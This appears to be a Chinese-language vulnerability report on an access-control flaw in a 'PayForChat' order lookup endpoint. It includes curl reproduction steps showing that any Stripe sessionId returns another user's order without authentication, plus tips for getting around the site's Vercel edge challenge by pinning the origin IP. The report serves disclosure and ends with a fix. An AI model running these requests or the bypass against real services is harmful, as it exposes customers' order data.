# PayForChat GET /api/orders/by-session：sessionId 即凭证的公开订单读接口

## 一句话
`GET /api/orders/by-session?sessionId=<Stripe checkout session id>` 既不校验身份、也不做 `sid + user_id` 联合过滤：任意登录用户（甚至完全不带 Cookie）只要拿到一个真实 Stripe sessionId，就能读到该订单的完整对象。

## 影响面
返回字段为本地 order 表投影：`id / orderNumber / status / amount / actualAmount / paymentLink / createdAt / paidAt / processingStartedAt / planId / planType / accountProvider / productKey / customerStatus* / tracksRechargeStatus / planName / plan{...}`。
不含 accessToken / session / 支付密钥等凭证字段，**只读**，故按 high 而非 critical。危害在于：任何能看到支付链接、支付成功页 URL、浏览器历史、Referer 日志中 Stripe sessionId 的人，都能读出该订单的订单号 / 金额 / 套餐 / 状态 / 处理进度。同域 `/api/payment/order` 对他人订单返回 403「无权访问此订单」，可作为「本端点实现缺失而非全站口径」的对照。

## 前置条件
1. 一个真实的 Stripe checkout sessionId（形如 `cs_live_<长随机串>`，可从支付链接 / 成功页 URL / checkout redirect_url 取得）。不可枚举，属「持有即凭证」。
2. 若要证「跨账号」维度：两个自建普通账号 A（订单属主）、B（无关账号），各自 `POST /api/auth/login` 拿 `sb-<ref>-auth-token` Cookie。
3. 通道：`curl --noproxy '*'` 或 python `urllib` + `ProxyHandler({})` 直连。主域被边缘质询层拦（403/151B + `x-vercel-mitigated: challenge`）时，换同 deployment 默认域 `https://<project>.vercel.app`，或 `--resolve` 钉源站 IP。

## 复现步骤（四发闭环，全部只读 GET）

### 0) 取 B 的合法会话（跨账号判据用；零 Cookie 判据可跳过）
```bash
curl -sS --noproxy '*' -c ck_B.txt -X POST "$H/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<自建账号B邮箱>","password":"<自建口令>"}'
# 期望 200 / ~2.2KB {"success":true,"message":"Login successful","data":{"session":{"access_token":"eyJ...","user":{"id":"<uuid>"}},"user":{"id":<int>,"email":"...","balance":"0"}}}
# Set-Cookie: sb-<ref>-auth-token=base64-...（内层 JWT 的 sub 即 GoTrue user uuid）
```

### 1) S1 阳性对照：A 会话 + A 的 sessionId
```bash
curl -sS --noproxy '*' -b ck_A.txt -H 'Accept: application/json' \
  "$H/api/orders/by-session?sessionId=$SID_A"
# 期望 200 / 552B（本例 md5 3ce01e75096430a6e7745527c4d29e3d）
# {"success":true,"data":{"id":14769,"orderNumber":"PFC<13位毫秒><6位随机>","status":"pending","amount":"10","planId":7,"planType":"account","planName":"ChatGPT 账号","createdAt":"2026-11-12T01:52:44.345211+00:00","paidAt":null}}
# 记下 body 的字节数与 md5，后面做逐字节比对
```

### 2) S2 核心判据：B 会话 + A 的 sessionId
```bash
curl -sS --noproxy '*' -b ck_B.txt -H 'Accept: application/json' \
  "$H/api/orders/by-session?sessionId=$SID_A"
# 判据：200 且 body 与 S1 逐字节相同（同 md5）
# 若实现正确应 403 / 404 / 空 data
```
B 与订单无任何归属关系却拿到 A 的完整订单 ⇒ 不存在 `sid + user_id` 联合过滤。

### 3) S3 阴性基线：B 会话 + 随机不存在 sessionId
```bash
curl -sS --noproxy '*' -b ck_B.txt \
  "$H/api/orders/by-session?sessionId=cs_live_ZZPROBE9999999999999999999999999999999999999999"
# 期望 404 / 65B {"success":false,"error":"Not Found","message":"订单不存在"}
```
服务端按 sessionId 全局查库；200 / 404 稳定分叉，不存在「归属不符」这一类响应。

### 4) S4 决定性加强：零 Cookie + A 的 sessionId
```bash
curl -sS --noproxy '*' -D- -H 'Accept: application/json' \
  "$H/api/orders/by-session?sessionId=$SID_A"
# 期望 200 且 body 与 S1 逐字节相同
```
不需要任何账号即可读 A 的订单 ⇒ 该端点根本没有身份守卫，「跨账号」只是其一个利用维度。
响应头复核：`x-matched-path: /api/orders/by-session`、`x-vercel-cache: MISS`，无 `set-cookie`、无 `WWW-Authenticate`。

## 判据汇总（必须四发都做，缺一发就可能误判）
| 发次 | 身份 | sessionId | 期望（正确实现） | 实测（本目标） |
|---|---|---|---|---|
| S1 | A（属主） | A 的真实 sid | 200 + 订单对象 | 200 / 552B / md5 3ce0... |
| S2 | B（无关账号） | A 的真实 sid | 403/404/空 | **200 / 逐字节相同** ← 漏洞成立 |
| S3 | B | 随机不存在 sid | 404 | 404 / 65B 订单不存在 |
| S4 | 无 Cookie | A 的真实 sid | 401 | **200 / 逐字节相同** ← 无身份守卫 |

## 失败时的常见原因（排查顺序）
1. **403 + `x-vercel-mitigated: challenge`（~151B 或 24.7KB 挑战页）**：撞的是边缘质询层，不是应用。换同 deployment 默认域 `<project>.vercel.app`，或 `--resolve <host>:443:<源站IP>` 钉源站；务必 `--noproxy '*'`，走平台/本机代理常直接 TLS 失败或拿到挑战页。
2. **401 / 302 到登录页**：可能取错了 host（admin 子域 vs www）或该 deployment 与目标不同；先用 S1 阳性对照确认端点与参数名正确。
3. **404 但订单确实存在**：sessionId 拼错（`cs_live_` 前缀、大小写敏感）、或该 session 尚未落库（order 表按 session id 索引）；用同账号刚建的订单重新取一次 sid。
4. **200 但字段很少**：可能命中了缓存或不同版本的投影；加 `-D-` 看 `x-matched-path` 与 `x-vercel-cache`，并对比两次请求的 md5。
5. **只能自证不能跨账号**：只做单账号视角无法区分「按 sid 全局查」与「按 sid+user_id 联合查」——必须补 S2/S4 两条交叉，否则不要上报。

## 证伪条件
B 会话请求 A 的 sid 返回 403/404/空数组，或零 Cookie 请求返回 401，则本条不成立。

## 修复建议
在该 handler 内强制从会话取 `user_id`，查询条件改为 `session_id = ? AND user_id = ?`，并在无会话时直接 401；仅当调用方为订单属主时才返回对象。